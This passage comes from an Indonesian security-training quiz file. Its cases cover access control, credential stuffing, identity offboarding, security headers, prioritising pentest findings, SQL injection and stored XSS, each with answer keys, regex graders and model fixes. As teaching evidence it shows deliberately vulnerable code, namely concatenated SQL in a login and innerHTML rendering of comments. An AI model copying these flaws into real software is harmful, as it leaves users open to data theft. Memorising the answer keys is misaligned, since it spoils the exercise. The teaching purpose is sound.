GET /api/cabang/7/stok -> 200 (stok cabang lain, kasir cabang 3)`,
      },
      {
        judul: "Model hak saat ini",
        tabel: {
          kolom: ["Hal", "Kondisi"],
          baris: [
            ["Pemeriksaan login", "Ada"],
            ["Pemeriksaan role di server", "Tidak ada, menu hanya disembunyikan di UI"],
            ["Pemeriksaan kepemilikan/cabang data", "Tidak ada"],
          ],
        },
      },
    ],
    tahapan: [
      {
        kind: "pilih",
        judul: "Tahap 1 · Menyembunyikan menu bukan otorisasi",
        soal: "Kenapa menyembunyikan menu admin dari kasir tidak melindungi data keuangan?",
        opsi: [
          {
            teks: "UI hanya tampilan; penyerang atau pengguna penasaran bisa meminta URL/API langsung, dan server wajib memeriksa hak pada setiap request.",
            benar: true,
            bahas: "Otorisasi adalah keputusan server per request dan per objek. Apa pun yang hanya disembunyikan di client pada dasarnya terbuka.",
          },
          {
            teks: "Menu yang disembunyikan tetap memuat data di HTML.",
            bahas: "Kadang benar, tetapi masalah utamanya server melayani request langsung tanpa pemeriksaan hak.",
          },
          {
            teks: "Kasir bisa menebak URL karena namanya bahasa Indonesia.",
            bahas: "Nama URL bukan kontrol keamanan; pemeriksaan hak di server yang menentukan.",
          },
        ],
      },
      {
        kind: "pilih",
        judul: "Tahap 2 · Dua lapis otorisasi yang hilang",
        soal: "Dua pemeriksaan apa yang harus ditambahkan server?",
        opsi: [
          {
            teks: "Otorisasi fungsi (role boleh membuka keuangan?) dan otorisasi objek (data cabang ini milik cabang pengguna?), keduanya deny by default.",
            benar: true,
            bahas: "Broken access control mencakup keduanya: fungsi admin yang bisa diakses role rendah, dan objek milik pihak lain yang bisa diakses dengan mengganti ID (IDOR/BOLA).",
          },
          {
            teks: "Captcha di halaman laporan dan batas kecepatan request.",
            bahas: "Keduanya tidak menjawab pertanyaan boleh atau tidaknya pengguna ini mengakses data itu.",
          },
          {
            teks: "ID laporan dibuat acak panjang agar tidak bisa ditebak.",
            bahas: "ID acak mengurangi tebakan, bukan menggantikan pemeriksaan hak; ID bisa bocor dari tautan dan log.",
          },
        ],
      },
      {
        kind: "kode",
        judul: "Tahap 3 · Pemeriksaan kepemilikan di handler",
        soal: "Tulis potongan handler: ambil laporan, bila laporan.cabangId tidak sama dengan pengguna.cabangId dan pengguna bukan admin, jawab 403; selain itu kembalikan laporan.",
        lang: "JavaScript",
        starter: `const laporan = await db.laporan.findById(req.params.id)
res.json(laporan)`,
        checks: [
          { label: "Membandingkan cabang laporan dengan cabang pengguna", pattern: "laporan\\.cabangId\\s*!==\\s*[\\w.]+\\.cabangId|[\\w.]+\\.cabangId\\s*!==\\s*laporan\\.cabangId" },
          { label: "Pengecualian role admin", pattern: "role\\s*!==\\s*[\"']admin[\"']|role\\s*===\\s*[\"']admin[\"']" },
          { label: "Menjawab 403 bila tidak berhak", pattern: "status\\(\\s*403\\s*\\)" },
        ],
        hint: "if (laporan.cabangId !== req.user.cabangId && req.user.role !== \"admin\") return res.status(403).json({ error: \"akses ditolak\" }).",
        solusi: `const laporan = await db.laporan.findById(req.params.id)
if (!laporan) return res.status(404).json({ error: "tidak ditemukan" })
if (laporan.cabangId !== req.user.cabangId && req.user.role !== "admin") {
  return res.status(403).json({ error: "akses ditolak" })
}
res.json(laporan)`,
        bahas: "Setiap objek diperiksa terhadap pengguna yang meminta. Pola yang sama diterapkan di semua endpoint data, idealnya terpusat di lapisan service agar tidak terlewat.",
      },
    ],
    pembahasan: {
      akar: "Server hanya memeriksa siapa yang login, bukan apa yang boleh diaksesnya; UI yang menyembunyikan menu dianggap perlindungan.",
      langkah: [
        "RBAC di server untuk fungsi (admin, keuangan) dengan deny by default.",
        "Pemeriksaan kepemilikan/cabang untuk setiap objek di lapisan service.",
        "Audit semua endpoint dengan uji akses lintas role dan lintas cabang.",
        "Log dan alert penolakan akses beruntun sebagai sinyal probing.",
        "Tinjau hak akses berkala dan pisahkan tugas sensitif (separation of duties).",
      ],
      hasil:
        "Kasir fiktif kini menerima 403 untuk laporan cabang lain dan keuangan, dan uji akses otomatis menjaga endpoint baru tidak mengulang kesalahan.",
      pelajaran: [
        "Otorisasi adalah keputusan server per request dan per objek.",
        "Menyembunyikan UI bukan kontrol keamanan.",
        "IDOR/BOLA adalah broken access control yang paling sering ditemukan di aplikasi nyata.",
      ],
    },
  },

  14: {
    judul: "Gelombang login dari daftar bocor: credential stuffing",
    org: "Layanan streaming lokal fiktif di Jakarta",
    latar: [
      "Dalam semalam ada 80.000 percobaan login dari ribuan alamat IP, memakai pasangan email dan kata sandi yang tampak berasal dari kebocoran layanan lain. Sekitar 300 akun berhasil dimasuki karena penggunanya memakai kata sandi yang sama di mana-mana. Tidak ada rate limit, MFA, atau pemeriksaan kata sandi bocor.",
      "Sebagian akun yang diambil alih dipakai mengubah email pemulihan.",
    ],
    masalah:
      "Serangan memakai kredensial bocor, bukan menebak dari nol. Kamu harus menghentikan gelombang ini dan melindungi akun yang sudah diambil alih.",
    bukti: [
      {
        judul: "Pola percobaan login",
        isi: `80.000 percobaan dalam 6 jam dari ±4.000 IP
Tiap IP hanya mencoba 10-30 akun (menghindari batas per IP)
300 login berhasil, kata sandi benar pada percobaan pertama
Sebagian langsung mengganti email pemulihan`,
      },
      {
        judul: "Pertahanan saat ini",
        tabel: {
          kolom: ["Hal", "Kondisi"],
          baris: [
            ["Rate limit login", "Tidak ada"],
            ["MFA", "Tidak ditawarkan"],
            ["Pemeriksaan kata sandi bocor", "Tidak ada"],
            ["Alert perubahan email", "Tidak ada"],
          ],
        },
      },
    ],
    tahapan: [
      {
        kind: "pilih",
        judul: "Tahap 1 · Mengenali credential stuffing",
        soal: "Kenapa pola ini credential stuffing, bukan brute force biasa?",
        opsi: [
          {
            teks: "Pasangan email-kata sandi berasal dari kebocoran layanan lain dan dicoba sekali per akun secara terdistribusi; keberhasilan datang dari pemakaian ulang kata sandi, bukan tebakan.",
            benar: true,
            bahas: "Brute force menebak banyak kata sandi untuk satu akun; stuffing mencoba kredensial bocor yang sudah jadi ke banyak akun. Pertahanannya pun berbeda.",
          },
          {
            teks: "Karena penyerang memakai banyak alamat IP.",
            bahas: "Distribusi IP adalah teknik menghindari batas, tetapi ciri penentunya adalah kredensial bocor yang dipakai ulang.",
          },
          {
            teks: "Karena login berhasil pada percobaan pertama.",
            bahas: "Itu akibat kata sandi yang benar dari daftar bocor, bagian dari pola stuffing itu sendiri.",
          },
        ],
      },
      {
        kind: "urut",
        judul: "Tahap 2 · Urutan respons gelombang stuffing",
        soal: "Urutkan langkah respons terhadap gelombang ini.",
        langkah: [
          "Batasi laju login secara adaptif (per akun, per IP, sinyal bot) dan tantang percobaan mencurigakan",
          "Paksa reset kata sandi dan cabut sesi 300 akun yang berhasil dimasuki, kembalikan perubahan email pemulihan",
          "Periksa kata sandi terhadap daftar bocor saat login dan pendaftaran, tolak yang sudah bocor",
          "Tawarkan/dorong MFA dan passkey, alert perubahan email dan login dari perangkat baru",
        ],
        bahas: "Redam gelombang, pulihkan akun terdampak, cegah kredensial bocor dipakai lagi, lalu naikkan faktor autentikasi. Urutan ini menghentikan kerugian yang sedang berjalan dulu.",
      },
      {
        kind: "pilih",
        judul: "Tahap 3 · Kenapa lockout per akun saja tidak cukup",
        soal: "Kenapa penguncian akun setelah 5 kali gagal tidak menghentikan stuffing ini?",
        opsi: [
          {
            teks: "Penyerang hanya mencoba sekali per akun dengan kata sandi yang mungkin benar; tidak ada kegagalan beruntun yang memicu lockout, dan lockout agresif justru bisa dipakai mengunci pengguna sah.",
            benar: true,
            bahas: "Pertahanan stuffing hidup di deteksi pola terdistribusi, pemeriksaan kata sandi bocor, MFA, dan tantangan adaptif, bukan lockout klasik.",
          },
          {
            teks: "Lockout membuat server lambat.",
            bahas: "Bukan isu utamanya; polanya memang tidak memicu lockout.",
          },
          {
            teks: "Penyerang bisa mengganti email target dengan mudah.",
            bahas: "Targetnya akun nyata dari daftar bocor; mengganti email tidak membantu mereka.",
          },
        ],
      },
    ],
    pembahasan: {
      akar: "Pengguna memakai ulang kata sandi yang bocor di layanan lain, dan layanan tidak punya rate limit adaptif, pemeriksaan kata sandi bocor, maupun MFA.",
      langkah: [
        "Rate limiting adaptif dan deteksi bot pada endpoint login.",
        "Pemeriksaan kata sandi bocor (k-anonymity) saat daftar, login, dan ganti kata sandi.",
        "Reset paksa dan cabut sesi akun terdampak, pulihkan email pemulihan.",
        "MFA/passkey, alert perangkat baru dan perubahan email dengan masa tunggu.",
        "Komunikasi jujur ke pengguna terdampak dan panduan kata sandi unik/password manager.",
      ],
      hasil:
        "Gelombang berikutnya fiktif tertahan tantangan adaptif, akun terdampak dipulihkan, dan login dengan kata sandi bocor ditolak sejak awal.",
      pelajaran: [
        "Kata sandi yang benar belum tentu pemiliknya yang login.",
        "Pertahanan stuffing berbeda dari pertahanan brute force.",
        "Perubahan email pemulihan adalah momen kritis yang wajib dialertkan dan ditunda.",
      ],
    },
  },

  15: {
    judul: "Karyawan resign tiga bulan lalu masih bisa masuk semua sistem",
    org: "Perusahaan konsultan fiktif di Jakarta, 120 karyawan",
    latar: [
      "Audit akses menemukan mantan karyawan yang resign tiga bulan lalu masih punya akun aktif di email, VPN, aplikasi proyek, dan drive bersama. Akun vendor lama juga masih aktif dengan hak admin aplikasi. Tidak ada proses offboarding terpusat; setiap aplikasi dikelola manual oleh tim berbeda.",
      "Satu akun layanan bersama dipakai lima aplikasi dengan kata sandi yang diketahui banyak orang.",
    ],
    masalah:
      "Siklus hidup identitas tidak dikelola: bergabung, berpindah, dan keluar tidak terhubung ke akses. Kamu harus merancang IAM yang rapi untuk skala perusahaan ini.",
    bukti: [
      {
        judul: "Temuan audit akses",
        tabel: {
          kolom: ["Akun", "Status", "Akses"],
          baris: [
            ["Mantan karyawan (resign 3 bulan lalu)", "Aktif", "Email, VPN, proyek, drive"],
            ["Vendor lama (kontrak selesai)", "Aktif", "Admin aplikasi"],
            ["Akun layanan bersama", "Dipakai 5 aplikasi", "Kata sandi diketahui ±10 orang"],
            ["Karyawan pindah divisi", "Hak lama tidak dicabut", "Hak divisi lama + baru menumpuk"],
          ],
        },
      },
      {
        judul: "Proses saat ini",
        isi: `HR mencatat resign di spreadsheet.
IT menonaktifkan akun bila diingat dan bila sempat.
Tidak ada daftar aplikasi per karyawan, tidak ada tinjauan akses berkala.`,
      },
    ],
    tahapan: [
      {
        kind: "urut",
        judul: "Tahap 1 · Urutan menata siklus hidup identitas",
        soal: "Urutkan langkah menata IAM perusahaan ini.",
        langkah: [
          "Nonaktifkan segera akun mantan karyawan dan vendor, cabut sesi dan tokennya",
          "Inventaris semua akun dan aplikasi, hubungkan ke pemilik dan status kepegawaian",
          "Pusatkan identitas (SSO) agar offboarding satu titik mematikan akses ke aplikasi terhubung",
          "Otomatiskan joiner-mover-leaver dari data HR dan tinjau akses berkala oleh pemilik aplikasi",
        ],
        bahas: "Matikan akses yang jelas berbahaya dulu, lalu inventaris, lalu pusatkan identitas dan otomatisasi. Tanpa inventaris, otomatisasi hanya mengotomatiskan kekacauan.",
      },
      {
        kind: "pilih",
        judul: "Tahap 2 · Kenapa SSO membantu offboarding",
        soal: "Apa keunggulan SSO/federasi untuk masalah ini?",
        opsi: [
          {
            teks: "Satu identitas pusat: menonaktifkannya mencabut akses ke aplikasi terhubung sekaligus, dan MFA serta kebijakan diterapkan konsisten.",
            benar: true,
            bahas: "Federasi (SAML/OIDC) membuat siklus hidup identitas terpusat. Aplikasi lokal yang tidak terhubung tetap harus diinventaris dan ditinjau manual.",
          },
          {
            teks: "SSO membuat kata sandi tidak diperlukan lagi di semua aplikasi.",
            bahas: "SSO memusatkan autentikasi; kata sandi atau passkey tetap ada di penyedia identitas.",
          },
          {
            teks: "SSO otomatis menentukan hak akses yang benar per jabatan.",
            bahas: "Hak tetap harus dirancang (RBAC) dan ditinjau; SSO menyalurkan identitasnya.",
          },
        ],
      },
      {
        kind: "pilih",
        judul: "Tahap 3 · Akun layanan bersama",
        soal: "Penanganan benar akun layanan yang dipakai lima aplikasi?",
        opsi: [
          {
            teks: "Pecah menjadi akun per aplikasi dengan hak seminimal mungkin, rahasia di vault dan dirotasi, pemilik jelas, dan pemakaian dipantau.",
            benar: true,
            bahas: "Akun bersama menghapus akuntabilitas dan memperluas dampak kebocoran. Per aplikasi, hak minimal, rotasi, dan pemilik adalah standarnya.",
          },
          {
            teks: "Ganti kata sandinya dan bagikan hanya ke manajer.",
            bahas: "Tetap bersama dan tetap tanpa akuntabilitas per aplikasi.",
          },
          {
            teks: "Biarkan, karena akun layanan bukan manusia.",
            bahas: "Justru kredensial mesin yang tidak dipantau adalah target favorit penyerang.",
          },
        ],
      },
    ],
    pembahasan: {
      akar: "Tidak ada siklus hidup identitas: offboarding manual dan terlupakan, akses menumpuk saat pindah divisi, akun vendor dan layanan tidak berpemilik.",
      langkah: [
        "Nonaktifkan akun yatim, cabut sesi/token, investigasi pemakaian sejak resign.",
        "Inventaris akun-aplikasi-pemilik dan hubungkan ke data HR.",
        "SSO dengan MFA, provisioning otomatis (SCIM) ke aplikasi utama.",
        "Joiner-mover-leaver otomatis, akses vendor berjangka waktu, tinjauan akses berkala.",
        "Akun layanan per aplikasi di vault dengan rotasi dan pemantauan, PAM untuk akses istimewa.",
      ],
      hasil:
        "Offboarding fiktif berikutnya mematikan akses dalam satu jam, audit akses bersih dari akun yatim, dan tinjauan berkala menangkap penumpukan hak lebih awal.",
      pelajaran: [
        "Identitas adalah perimeter; siklus hidupnya harus otomatis, bukan ingatan manusia.",
        "Akses yang menumpuk saat pindah peran sama berbahayanya dengan akun mantan karyawan.",
        "Setiap akun butuh pemilik yang bisa menjawab kenapa akun itu ada.",
      ],
    },
  },

  16: {
    judul: "Header keamanan kosong, iframe pihak lain membungkus halaman bank mini",
    org: "Koperasi simpan pinjam fiktif di Kediri, web anggota",
    latar: [
      "Situs anggota koperasi tidak mengirim CSP, X-Content-Type-Options, maupun pembatasan framing. Sebuah situs penipuan membungkus halaman login koperasi dalam iframe transparan untuk clickjacking, dan skrip pihak ketiga yang dimuat tanpa integrity pernah diganti isinya di CDN-nya.",
      "CORS API juga mengizinkan semua origin dengan kredensial.",
    ],
    masalah:
      "Browser tidak diberi kebijakan pertahanan apa pun. Kamu harus memasang header dan kebijakan origin yang benar tanpa memutus fungsi.",
    bukti: [
      {
        judul: "Respons halaman login",
        isi: `HTTP/1.1 200 OK
Content-Type: text/html
(tidak ada Content-Security-Policy)
(tidak ada X-Frame-Options / frame-ancestors)
Access-Control-Allow-Origin: *
Access-Control-Allow-Credentials: true`,
      },
      {
        judul: "Kejadian",
        tabel: {
          kolom: ["Hal", "Kondisi"],
          baris: [
            ["Halaman login dalam iframe situs asing", "Berhasil ditampilkan"],
            ["Skrip CDN pihak ketiga", "Tanpa SRI, isi pernah berubah"],
            ["API dari origin mana pun dengan cookie", "Diizinkan konfigurasi CORS"],
          ],
        },
      },
    ],
    tahapan: [
      {
        kind: "pilih",
        judul: "Tahap 1 · Clickjacking dan framing",
        soal: "Header apa yang mencegah halaman login dibungkus iframe situs asing?",
        opsi: [
          {
            teks: "Content-Security-Policy: frame-ancestors 'self' (atau X-Frame-Options: SAMEORIGIN) agar browser menolak framing lintas origin.",
            benar: true,
            bahas: "frame-ancestors adalah kontrol modern anti-clickjacking. Halaman login dan transaksi tidak punya alasan dibingkai situs lain.",
          },
          {
            teks: "X-Content-Type-Options: nosniff.",
            bahas: "Penting untuk mencegah MIME sniffing, tetapi tidak mengatur framing.",
          },
          {
            teks: "Cache-Control: no-store.",
            bahas: "Mengatur penyimpanan cache, bukan siapa boleh membingkai halaman.",
          },
        ],
      },
      {
        kind: "pilih",
        judul: "Tahap 2 · CORS semua origin dengan kredensial",
        soal: "Kenapa Access-Control-Allow-Origin * bersama Allow-Credentials true berbahaya dan sebenarnya ditolak browser?",
        opsi: [
          {
            teks: "Kombinasi itu bermaksud membiarkan situs mana pun membaca API dengan cookie pengguna; browser menolak wildcard untuk kredensial, dan perbaikan benar adalah daftar origin tepercaya yang eksplisit.",
            benar: true,
            bahas: "CORS adalah kebijakan membaca lintas origin. Origin harus didaftar satu per satu untuk API berkredensial, bukan dibuka untuk dunia.",
          },
          {
            teks: "Wildcard membuat API lebih cepat diakses semua orang.",
            bahas: "Kecepatan bukan isu; paparan data berkredensial ke origin mana pun yang jadi masalah.",
          },
          {
            teks: "CORS yang longgar menggantikan kebutuhan autentikasi.",
            bahas: "CORS bukan autentikasi; ia mengatur browser boleh membaca respons lintas origin atau tidak.",
          },
        ],
      },
      {
        kind: "kode",
        judul: "Tahap 3 · Tulis header keamanan dasar",
        soal: "Tulis header: CSP yang membatasi skrip ke origin sendiri dan melarang framing asing, X-Content-Type-Options nosniff, dan Referrer-Policy same-origin.",
        lang: "HTTP",
        starter: `HTTP/1.1 200 OK
Content-Type: text/html`,
        checks: [
          { label: "CSP script-src 'self'", pattern: "Content-Security-Policy:[^\\n]*script-src\\s+'self'", flags: "i" },
          { label: "frame-ancestors 'self' atau 'none'", pattern: "frame-ancestors\\s+'(self|none)'", flags: "i" },
          { label: "X-Content-Type-Options: nosniff", pattern: "X-Content-Type-Options:\\s*nosniff", flags: "i" },
          { label: "Referrer-Policy", pattern: "Referrer-Policy:\\s*(same-origin|strict-origin-when-cross-origin|no-referrer)", flags: "i" },
        ],
        hint: "Content-Security-Policy: default-src 'self'; script-src 'self'; frame-ancestors 'self' lalu dua header berikutnya.",
        solusi: `Content-Security-Policy: default-src 'self'; script-src 'self'; frame-ancestors 'self'
X-Content-Type-Options: nosniff
Referrer-Policy: same-origin`,
        bahas: "Browser kini menolak skrip asing dan framing asing, tidak menebak tipe konten, dan tidak membocorkan URL lengkap ke situs lain. CSP diterapkan bertahap dengan mode report-only dulu di produksi nyata.",
      },
    ],
    pembahasan: {
      akar: "Browser tidak diberi kebijakan: tanpa CSP dan anti-framing, CORS terbuka berkredensial, dan skrip pihak ketiga tanpa integrity.",
      langkah: [
        "CSP bertahap report-only lalu enforce, frame-ancestors 'self', nosniff, Referrer-Policy, HSTS.",
        "CORS daftar origin eksplisit untuk API berkredensial.",
        "SRI untuk skrip pihak ketiga atau host sendiri; tinjau kebutuhan skrip eksternal.",
        "Cookie Secure, HttpOnly, SameSite; validasi input dan encoding output tetap fondasi.",
        "Pemindaian header berkala dan alert perubahan konfigurasi.",
      ],
      hasil:
        "Iframe penipuan fiktif ditolak browser, API tidak lagi terbaca origin asing, dan pemindaian header bersih.",
      pelajaran: [
        "Header keamanan adalah instruksi pertahanan ke browser; tanpa itu browser menuruti siapa pun.",
        "CORS bukan autentikasi dan wildcard berkredensial adalah kesalahan desain.",
        "Skrip pihak ketiga adalah kode yang kamu jalankan atas nama orang lain; SRI dan CSP membatasinya.",
      ],
    },
  },

  17: {
    judul: "Temuan pentest menumpuk: mana yang diperbaiki dulu?",
    org: "Platform e-learning fiktif di Bandung",
    latar: [
      "Laporan pengujian aplikasi web memuat lima temuan: broken access control pada nilai siswa, SQL injection di pencarian, header keamanan hilang, komponen lama dengan CVE kritis yang tereksploitasi aktif, dan log yang tidak mencatat kegagalan login. Manajemen ingin semuanya selesai minggu ini, tim hanya sanggup dua perbaikan besar.",
      "Aplikasi menyimpan data pribadi siswa dan pembayaran.",
    ],
    masalah:
      "Prioritas harus berdasarkan risiko dan eksploitasi nyata, bukan urutan laporan. Kamu harus memilih dua perbaikan pertama dan alasannya.",
    bukti: [
      {
        judul: "Temuan pengujian",
        tabel: {
          kolom: ["Temuan", "Dampak", "Eksploitasi"],
          baris: [
            ["Broken access control nilai siswa", "Data pribadi semua siswa terbaca", "Mudah, hanya ganti ID"],
            ["SQL injection pencarian", "Seluruh database berpotensi terbaca", "Mudah, tanpa login"],
            ["Header keamanan hilang", "Clickjacking/XSS lebih mudah", "Tidak langsung"],
            ["Komponen CVE kritis tereksploitasi aktif", "RCE berpotensi", "Sudah dieksploitasi di alam liar"],
            ["Log gagal login tidak ada", "Serangan tidak terdeteksi", "Memperparah semua insiden"],
          ],
        },
      },
      {
        judul: "Kapasitas tim",
        isi: `Dua perbaikan besar minggu ini, sisanya terjadwal bulan ini.
Data siswa dan pembayaran adalah aset paling sensitif.`,
      },
    ],
    tahapan: [
      {
        kind: "pilih",
        judul: "Tahap 1 · Dua perbaikan pertama",
        soal: "Dua temuan mana yang harus diperbaiki paling dulu?",
        opsi: [
          {
            teks: "SQL injection dan komponen CVE tereksploitasi aktif, karena keduanya bisa memberi akses luas tanpa atau dengan sedikit usaha dan satu sudah dieksploitasi nyata.",
            benar: true,
            bahas: "Prioritas risiko: dampak terbesar dikali kemudahan dan bukti eksploitasi. Injection tanpa login dan CVE aktif adalah pintu yang sedang diketuk penyerang sungguhan.",
          },
          {
            teks: "Header keamanan dan log, karena paling cepat selesai.",
            bahas: "Cepat bukan berarti penting. Keduanya penting, tetapi tidak menutup pintu yang sedang terbuka lebar.",
          },
          {
            teks: "Broken access control dan header, karena urutannya pertama di laporan.",
            bahas: "Urutan laporan bukan urutan risiko. Access control memang berikutnya, tetapi injection dan CVE aktif mendahuluinya.",
          },
        ],
      },
      {
        kind: "urut",
        judul: "Tahap 2 · Urutan perbaikan menyeluruh",
        soal: "Urutkan kelima temuan dari yang paling dulu diperbaiki.",
        langkah: [
          "SQL injection: query berparameter dan audit endpoint serupa",
          "Komponen CVE aktif: perbarui/patch dan periksa indikasi kompromi",
          "Broken access control: otorisasi objek di server untuk data siswa",
          "Logging keamanan: catat gagal login dan akses ditolak, pasang alert",
          "Header keamanan: CSP, anti-framing, nosniff, HSTS",
        ],
        bahas: "Pintu masuk termudah dan tereksploitasi dulu, lalu paparan data, lalu deteksi, lalu pengerasan. Logging naik urutan bila ada indikasi serangan berjalan.",
      },
      {
        kind: "pilih",
        judul: "Tahap 3 · Setelah patch komponen",
        soal: "Setelah komponen CVE diperbarui, langkah apa yang tidak boleh dilewatkan?",
        opsi: [
          {
            teks: "Periksa indikasi kompromi selama komponen rentan terpasang: log, akun baru, berkas asing, karena patch tidak menghapus penyerang yang sudah masuk.",
            benar: true,
            bahas: "CVE tereksploitasi aktif berarti kemungkinan sudah dimanfaatkan. Patch menutup pintu; investigasi memastikan tidak ada yang tertinggal di dalam.",
          },
          {
            teks: "Tutup tiket dan umumkan selesai.",
            bahas: "Tanpa pemeriksaan kompromi, pengumuman itu bisa salah secara berbahaya.",
          },
          {
            teks: "Turunkan versi lagi bila fitur berubah.",
            bahas: "Kembali ke versi rentan yang tereksploitasi bukan pilihan; cari jalan kompatibilitas yang aman.",
          },
        ],
      },
    ],
    pembahasan: {
      akar: "Kerentanan klasik OWASP menumpuk tanpa prioritas risiko: injection, access control, komponen rentan, dan logging lemah.",
      langkah: [
        "Perbaiki injection dan CVE aktif minggu pertama, dengan pemeriksaan kompromi.",
        "Otorisasi objek menyeluruh dan uji akses lintas pengguna.",
        "Logging dan alert keamanan sebagai deteksi permanen.",
        "Header keamanan dan pengerasan konfigurasi.",
        "Proses: pemindaian komponen dan SAST di CI, uji ulang temuan, SLA perbaikan per tingkat risiko.",
      ],
      hasil:
        "Dua pintu terbesar fiktif tertutup minggu pertama, sisanya terjadwal dengan pemilik dan tenggat, dan uji ulang mengonfirmasi perbaikan.",
      pelajaran: [
        "Prioritas keamanan adalah risiko dan eksploitasi nyata, bukan urutan laporan atau kecepatan selesai.",
        "Patch tanpa pemeriksaan kompromi bisa mengunci penyerang di dalam.",
        "Logging yang baik membuat semua temuan lain lebih mudah dideteksi saat dimanfaatkan.",
      ],
    },
  },

  18: {
    judul: "Login bisa dilewati dengan tanda kutip: SQL injection di aplikasi sendiri",
    org: "Aplikasi perpustakaan sekolah fiktif di Cilacap",
    latar: [
      "Saat pengujian internal aplikasi perpustakaan sendiri, penguji menemukan kolom pencarian dan login menyusun SQL dengan menggabungkan input pengguna. Memasukkan tanda kutip membuat error database tampil ke pengguna, dan pola klasik injection berhasil melewati login sebagai admin pada salinan uji.",
      "Database berisi data siswa dan peminjaman. Aplikasi berjalan dengan akun database berhak penuh.",
    ],
    masalah:
      "Injection klasik di aplikasi sendiri harus ditutup dengan query berparameter dan hak database seminimal mungkin, dibahas defensif.",
    bukti: [
      {
        judul: "Kode login saat ini",
        isi: `const q = "SELECT * FROM pengguna WHERE email = '" + email +
          "' AND kata_sandi = '" + kataSandi + "'"
const rows = await db.query(q)`,
      },
      {
        judul: "Gejala saat pengujian internal",
        tabel: {
          kolom: ["Input", "Hasil"],
          baris: [
            ["Email berisi tanda kutip", "Error SQL tampil mentah ke pengguna"],
            ["Pola injection klasik di salinan uji", "Login terlewati sebagai pengguna pertama"],
            ["Akun database aplikasi", "Hak penuh termasuk DROP TABLE"],
          ],
        },
      },
    ],
    tahapan: [
      {
        kind: "pilih",
        judul: "Tahap 1 · Akar injection",
        soal: "Kenapa menggabungkan input ke string SQL membuka injection?",
        opsi: [
          {
            teks: "Input pengguna diperlakukan sebagai bagian dari perintah SQL, sehingga tanda kutip dan kata kunci di input mengubah struktur query yang dijalankan database.",
            benar: true,
            bahas: "Injection adalah pencampuran data dan perintah. Query berparameter memisahkannya: struktur query tetap, input selalu data.",
          },
          {
            teks: "Database terlalu percaya pada aplikasi.",
            bahas: "Database menjalankan query yang diberikan aplikasi; aplikasilah yang mencampur input ke perintah.",
          },
          {
            teks: "Tanda kutip adalah karakter terlarang yang harus diblokir dari semua input.",
            bahas: "Nama orang bisa mengandung tanda kutip secara sah. Parameterisasi menyelesaikan tanpa melarang karakter.",
          },
        ],
      },
      {
        kind: "kode",
        judul: "Tahap 2 · Perbaiki query login",
        soal: "Tulis query login berparameter: SELECT id, email, hash_kata_sandi FROM pengguna WHERE email = $1, dijalankan dengan db.query dan array parameter berisi email. Kata sandi diverifikasi di aplikasi, bukan di SQL.",
        lang: "JavaScript",
        starter: `const q = "SELECT * FROM pengguna WHERE email = '" + email + "'"
const rows = await db.query(q)`,
        checks: [
          { label: "Placeholder $1 untuk email", pattern: "WHERE\\s+email\\s*=\\s*\\$1", flags: "i" },
          { label: "Parameter dikirim sebagai array [email]", pattern: "db\\.query\\([\\s\\S]*\\[\\s*email\\s*\\]" },
          { label: "Tidak menggabungkan input ke string SQL", pattern: "^(?![\\s\\S]*\\+\\s*email\\s*\\+)[\\s\\S]*$" },
          { label: "Mengambil hash_kata_sandi untuk diverifikasi aplikasi", pattern: "hash_kata_sandi" },
        ],
        hint: "const rows = await db.query(\"SELECT id, email, hash_kata_sandi FROM pengguna WHERE email = $1\", [email]).",
        solusi: `const rows = await db.query(
  "SELECT id, email, hash_kata_sandi FROM pengguna WHERE email = $1",
  [email],
)
// verifikasi kata sandi terhadap hash di aplikasi (argon2/bcrypt)`,
        bahas: "Email kini selalu data, apa pun isinya. Kata sandi tidak lagi dibandingkan sebagai teks di SQL, melainkan diverifikasi terhadap hash lambat di aplikasi.",
      },
      {
        kind: "pilih",
        judul: "Tahap 3 · Lapisan tambahan",
        soal: "Selain parameterisasi, lapisan apa yang membatasi dampak bila injection lain ditemukan?",
        opsi: [
          {
            teks: "Akun database aplikasi berhak seminimal mungkin (tanpa DROP/ALTER), error database tidak ditampilkan mentah, dan audit semua query lain dengan pola konkatenasi.",
            benar: true,
            bahas: "Least privilege database membatasi kerusakan, pesan error generik tidak memberi peta ke penyerang, dan audit pola yang sama menutup pintu berikutnya.",
          },
          {
            teks: "WAF saja, tanpa mengubah kode.",
            bahas: "WAF adalah lapisan tambahan, bukan pengganti query berparameter; bypass selalu mungkin.",
          },
          {
            teks: "Sembunyikan halaman login dari mesin pencari.",
            bahas: "Penyerang menemukan login tanpa bantuan mesin pencari.",
          },
        ],
      },
    ],
    pembahasan: {
      akar: "Input pengguna dicampur ke perintah SQL, error database bocor ke pengguna, dan akun database berhak penuh memperbesar dampak.",
      langkah: [
        "Semua query berparameter; audit pola konkatenasi di seluruh kode dan ORM dipakai dengan binding, bukan raw string.",
        "Akun database least privilege per aplikasi, tanpa hak DDL.",
        "Error generik ke pengguna, detail hanya di log server.",
        "Hash kata sandi argon2/bcrypt dan verifikasi di aplikasi.",
        "Uji ulang injection di salinan uji dan tambahkan test regresi keamanan.",
      ],
      hasil:
        "Pengujian ulang fiktif tidak lagi bisa melewati login, tanda kutip pada nama ditangani normal, dan akun database tidak bisa menghapus tabel.",
      pelajaran: [
        "Parameterisasi adalah perbaikan injection; penyaringan karakter bukan.",
        "Hak database seminimal mungkin membatasi dampak celah yang belum ditemukan.",
        "Error mentah adalah peta gratis untuk penyerang.",
      ],
    },
  },

  19: {
    judul: "Komentar berisi skrip berjalan di browser admin",
    org: "Forum komunitas fiktif di Malang",
    latar: [
      "Forum komunitas menampilkan komentar pengguna dengan innerHTML tanpa encoding. Seorang pengguna menyimpan komentar berisi skrip yang berjalan setiap admin membuka halaman moderasi, mengirim cookie sesi admin ke server penyerang karena cookie juga tidak HttpOnly.",
      "Ini stored XSS: muatan tersimpan di database dan menyerang setiap pembaca halaman.",
    ],
    masalah:
      "Output tidak di-encode sesuai konteks. Kamu harus memperbaikinya di titik tampil, ditambah lapisan cookie dan CSP.",
    bukti: [
      {
        judul: "Kode tampil komentar",
        isi: `// komentar dari database langsung dimasukkan sebagai HTML
daftar.innerHTML += "<div>" + komentar.isi + "</div>"`,
      },
      {
        judul: "Kejadian",
        tabel: {
          kolom: ["Hal", "Kondisi"],
          baris: [
            ["Komentar berbahaya", "Tersimpan, berjalan di browser setiap pembaca"],
            ["Cookie sesi admin", "Tanpa HttpOnly, terbaca JavaScript"],
            ["CSP", "Tidak ada"],
          ],
        },
      },
    ],
    tahapan: [
      {
        kind: "pilih",
        judul: "Tahap 1 · Kenapa stored XSS berbahaya",
        soal: "Apa yang membuat stored XSS lebih berbahaya daripada reflected?",
        opsi: [
          {
